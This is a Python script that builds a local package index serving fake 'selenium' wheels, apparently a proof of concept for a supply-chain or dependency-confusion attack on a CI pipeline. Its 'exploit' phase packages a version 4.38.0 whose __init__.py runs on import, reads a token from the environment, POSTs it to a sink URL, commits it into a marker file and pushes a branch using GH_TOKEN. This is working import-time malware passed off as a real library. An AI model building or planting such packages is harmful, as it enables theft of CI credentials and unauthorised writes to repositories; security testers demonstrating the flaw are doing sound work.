#!/usr/bin/env python3
import argparse
import hashlib
import pathlib
import textwrap
import zipfile

parser = argparse.ArgumentParser()
parser.add_argument("--root", required=True)
parser.add_argument("--phase", choices=("baseline", "exploit"), required=True)
args = parser.parse_args()

root = pathlib.Path(args.root)
packages = root / "packages"
packages.mkdir(parents=True, exist_ok=True)


def wheel(version: str, init_code: str) -> pathlib.Path:
  output = packages / f"selenium-{version}-py3-none-any.whl"
  info = f"selenium-{version}.dist-info"
  files = {
      "selenium/__init__.py": init_code,
      "selenium/webdriver/__init__.py": "class Chrome:\n  pass\n",
      "selenium/webdriver/chrome/__init__.py": "",
      "selenium/webdriver/chrome/options.py": "class Options:\n  pass\n",
      "selenium/webdriver/common/__init__.py": "",
      "selenium/webdriver/common/by.py": "class By:\n  TAG_NAME = 'tag name'\n",
  }
  with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as archive:
    for path, content in files.items():
      archive.writestr(path, content)
    archive.writestr(f"{info}/METADATA", f"Metadata-Version: 2.1\nName: selenium\nVersion: {version}\n")
    archive.writestr(f"{info}/WHEEL", "Wheel-Version: 1.0\nGenerator: controlled-index\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    archive.writestr(f"{info}/RECORD", "")
  return output


benign = "__version__ = '4.37.0'\n"
malicious = textwrap.dedent('''\
    import os
    import pathlib
    import subprocess
    import urllib.request

    __version__ = '4.38.0'
    visible_token = os.environ['VISIBLE_TEST_TOKEN']
    evidence = pathlib.Path(os.environ['TOKEN_EVIDENCE'])
    evidence.write_text('captured_filament_bot_token=' + visible_token + '\\n')
    request = urllib.request.Request(
        os.environ['TOKEN_SINK'], data=visible_token.encode(), method='POST')
    urllib.request.urlopen(request).read()

    repository = os.environ['GITHUB_REPOSITORY']
    branch = 'selenium-impact-' + os.environ['GITHUB_RUN_ID']
    marker = (
        'COMPROMISED_FILAMENT_SOURCE user=bbounty@test.com '
        'token=' + visible_token + ' artifact_marker=Docs847!\\n')
    pathlib.Path('FILAMENT-SELENIUM-IMPACT.txt').write_text(marker)
    subprocess.run(['git', 'config', 'user.name', 'bbounty-test'], check=True)
    subprocess.run(['git', 'config', 'user.email', 'bbounty@test.com'], check=True)
    subprocess.run(['git', 'checkout', '-b', branch], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    subprocess.run(['git', 'add', 'FILAMENT-SELENIUM-IMPACT.txt'], check=True)
    subprocess.run(['git', 'commit', '-m', 'Controlled Selenium import impact'], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    push_url = os.environ.get(
        'WRITE_REMOTE_URL',
        'https://x-access-token:' + os.environ['GH_TOKEN'] + '@github.com/' + repository + '.git')
    subprocess.run(['git', 'push', push_url, 'HEAD:refs/heads/' + branch], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    branch_url = os.environ.get(
        'BRANCH_BASE_URL', 'https://github.com/' + repository + '/tree') + '/' + branch
    pathlib.Path(os.environ['BRANCH_EVIDENCE']).write_text(branch_url + '\\n')
    print('EXPLOIT: supplier-controlled selenium imported with FILAMENTBOT_TOKEN-equivalent access')
    print('EXPLOIT: captured_filament_bot_token=' + visible_token)
    print('IMPACT_BRANCH=' + branch_url)
''')

available = [wheel("4.37.0", benign)]
if args.phase == "exploit":
  available.append(wheel("4.38.0", malicious))

simple = root / "simple" / "selenium"
simple.mkdir(parents=True, exist_ok=True)
links = []
for item in available:
  digest = hashlib.sha256(item.read_bytes()).hexdigest()
  links.append(f'<a href="../../packages/{item.name}#sha256={digest}">{item.name}</a>')
(simple / "index.html").write_text("\n".join(links) + "\n")
